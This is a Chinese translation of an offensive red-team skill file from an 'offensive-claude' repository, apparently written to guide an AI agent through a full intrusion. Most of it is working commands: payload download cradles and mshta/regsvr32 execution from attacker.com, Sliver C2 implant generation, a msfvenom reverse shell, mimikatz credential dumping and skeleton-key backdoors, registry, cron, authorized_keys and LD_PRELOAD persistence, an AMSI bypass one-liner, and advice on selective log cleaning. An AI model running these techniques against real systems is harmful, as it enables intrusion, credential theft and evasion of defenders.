---
name: red-team-ops
title: 红队作战
description: 在端到端执行完整红队交战时使用——初始访问、持久化、提权、防御规避、C2 基础设施、EDR 绕过、就地取材
platforms: [all]
severity_hint: 按实际影响评估
tags: [offensive-claude, red-team-ops]
source: https://github.com/hypnguyen1209/offensive-claude/blob/main/skills/red-team-ops/SKILL.md
license: MIT
author: hypnguyen1209
---

# 红队作战

## 何时启用

- 模拟高级持续性威胁（APT）行动
- 测试检测与响应能力
- 建立持久化访问与 C2
- 规避 EDR/AV/SIEM 检测
- 在失陷主机上提权
- 规划数据外泄

## 初始访问

### 钓鱼载荷
```bash
# Office 宏（VBA）
# - AutoOpen/Document_Open 触发
# - 下载 cradle：PowerShell IEX 或 certutil
# - 沙箱规避：检查是否加入域、用户交互延迟

# HTA（HTML Application）
mshta http://attacker.com/payload.hta

# ISO/IMG 挂载（绕过 MOTW）
# 将 LNK + DLL 打包进 ISO → 双击挂载，LNK 执行 DLL

# 带内嵌脚本的 OneNote（.one）
# 在伪造的“双击查看”图片后面拖放 .bat/.hta

# DLL 侧加载
# 寻找从 CWD 加载 DLL 的合法签名 EXE
# 在投递包中把恶意 DLL 与合法 EXE 放在一起
```

### 投递机制
```
# 走私越过邮件网关：
# - 带密码的 ZIP（密码写在邮件正文里）
# - HTML smuggling（JS 构造 blob → 下载文件）
# - 指向攻击者控制站点的二维码
# - 合法文件共享（OneDrive、Google Drive 链接）
```

## 命令与控制（C2）

### 基础设施搭建
```bash
# Sliver C2
sliver-server
> generate --mtls attacker.com --os windows --arch amd64 --format exe --save implant.exe
> mtls --lhost 0.0.0.0 --lport 443
> https --lhost 0.0.0.0 --lport 8443 --domain legit-looking.com

# 域前置 / CDN 隐藏
# 使用高信誉域名（cloudfront、azure CDN）
# C2 流量看起来就像到 CDN 的合法 HTTPS

# 重定向器
# socat TCP-LISTEN:443,fork TCP:c2-server:443
# Apache mod_rewrite 规则以过滤蓝队探测

# Malleable C2 配置文件（Cobalt Strike）
# 模仿合法流量模式（Slack、Teams、O365）
```

### C2 通信模式
```
# DNS over HTTPS（DoH）——与正常流量混在一起
# 域前置——SNI 与 Host 头不一致
# 命名管道——内部横向移动且不产生网络流量
# SMB beacon——与正常 AD 流量混在一起
# WebSocket——通过代理维持持久连接
```

## 持久化

### Windows
```powershell
# 注册表 Run 键
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "Update" /d "C:\path\payload.exe"

# 计划任务
schtasks /create /tn "SystemUpdate" /tr "C:\path\payload.exe" /sc onlogon /ru SYSTEM

# WMI 事件订阅（无文件）
# __EventFilter + __EventConsumer + __FilterToConsumerBinding

# DLL 搜索顺序劫持
# 将恶意 DLL 放入应用目录（先于 System32 加载）

# COM 对象劫持
# 修改 CLSID InprocServer32 指向恶意 DLL

# 黄金票据（域级持久化）
# 拿到 krbtgt 哈希后，可为任意用户无限期生成票据

# DSRM（目录服务还原模式）
# 修改 DSRM 密码 → 即使 krbtgt 已轮换，仍可后门化 DC

# Skeleton Key（内存中打补丁的 DC）
mimikatz "privilege::debug" "misc::skeleton"
# 此后任何用户都可用密码 "mimikatz" 认证
```

### Linux
```bash
# SSH authorized_keys
echo "ssh-rsa AAAA... attacker" >> ~/.ssh/authorized_keys

# Cron 任务
echo "* * * * * /tmp/.backdoor" | crontab -

# Systemd 服务
# /etc/systemd/system/update.service → ExecStart=/path/payload

# LD_PRELOAD
echo "/path/malicious.so" > /etc/ld.so.preload

# PAM 后门
# 修改 pam_unix.so 以接受硬编码密码

# 内核模块（rootkit）
insmod rootkit.ko
```

## 提权

### Windows
```powershell
# 令牌模拟（SeImpersonatePrivilege）
# Potato 家族：JuicyPotato、PrintSpoofer、GodPotato、SweetPotato
PrintSpoofer.exe -i -c "cmd /c whoami"

# 未加引号的服务路径
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows"

# 弱服务权限
# sc qc ServiceName → 检查 SERVICE_CHANGE_CONFIG
# 替换二进制或修改 binpath

# AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
msfvenom -p windows/x64/shell_reverse_tcp LHOST=IP LPORT=PORT -f msi > shell.msi

# 凭据收集
mimikatz "privilege::debug" "sekurlsa::logonpasswords"
mimikatz "lsadump::sam"
mimikatz "lsadump::dcsync /user:Administrator"
```

### Linux
```bash
# SUID 二进制
find / -perm -4000 -type f 2>/dev/null
# 查 GTFOBins 进行利用

# Sudo 配置错误
sudo -l
# (ALL) NOPASSWD: /usr/bin/vim → :!sh

# Capabilities
getcap -r / 2>/dev/null
# python3 上带 cap_setuid+ep → python3 -c 'import os;os.setuid(0);os.system("/bin/sh")'

# 内核漏洞
uname -r
# 在 exploit-db 中搜索对应内核版本

# 可写的 /etc/passwd
echo 'root2:$(openssl passwd pass):0:0::/root:/bin/bash' >> /etc/passwd

# Docker 逃逸
# 特权容器：挂载宿主机文件系统
# 暴露的 Docker socket：创建特权容器
```

## 防御规避

### EDR 绕过
```
# 解除 ntdll.dll 钩子
# 1. 从磁盘映射一份全新的 ntdll
# 2. 用干净副本覆盖已加载 ntdll 的 .text 段
# 3. 此后系统调用即可绕过 EDR 钩子

# 直接/间接系统调用
# 完全跳过 ntdll——直接调用 syscall 指令
# 间接方式：JMP 到 ntdll 内部的 syscall;ret（避免被检测到非 ntdll 发起的 syscall）

# ETW 打补丁
# 将 EtwEventWrite 补丁为立即 ret
# 致盲 .NET/PowerShell 日志

# AMSI 绕过
# 将 AmsiScanBuffer 打补丁为返回 AMSI_RESULT_CLEAN
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)

# 进程注入技术：
# - Early bird APC 注入
# - Module stomping（覆盖合法 DLL 的 .text）
# - 线程池注入
# - Phantom DLL hollowing
```

### 就地取材（LOLBins）
```powershell
# 下载
certutil -urlcache -split -f http://attacker.com/payload.exe C:\temp\payload.exe
bitsadmin /transfer job /download /priority high http://attacker.com/payload.exe C:\temp\payload.exe
powershell IEX(New-Object Net.WebClient).DownloadString('http://attacker.com/script.ps1')

# 执行
rundll32 payload.dll,EntryPoint
mshta javascript:a=GetObject("script:http://attacker.com/payload.sct")
regsvr32 /s /n /u /i:http://attacker.com/payload.sct scrobj.dll
wmic process call create "payload.exe"

# 横向移动
wmic /node:TARGET process call create "cmd /c payload"
winrs -r:TARGET cmd
```

## 数据外泄

```bash
# DNS 外泄（慢但隐蔽）
# 将数据编码进子域名查询：base64chunk.attacker.com

# 走合法服务的 HTTPS
# 上传到 paste 站点、云存储、代码仓库

# 隐写术
# 将数据隐藏在图片/文档中

# 分块随时间传输
# 模仿正常流量模式，遵守工作时间
```

## OPSEC 注意事项

- 对落地文件做时间戳篡改
- 有选择地清理事件日志（不要整体清空——那很可疑）
- 尽可能使用合法管理工具
- 让 C2 beacon 的时间节奏匹配正常流量模式
- 避免从失陷主机发起扫描（使用 pivot 工具）
- 定期轮换基础设施
- 为不同交战阶段使用彼此隔离的基础设施

---

> 来源：[offensive-claude](https://github.com/hypnguyen1209/offensive-claude/blob/main/skills/red-team-ops/SKILL.md)
> 作者：hypnguyen1209；许可证：MIT
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
> 上游 references/scripts 未随本技能导入；需要时请查看 source 中的同目录文件。
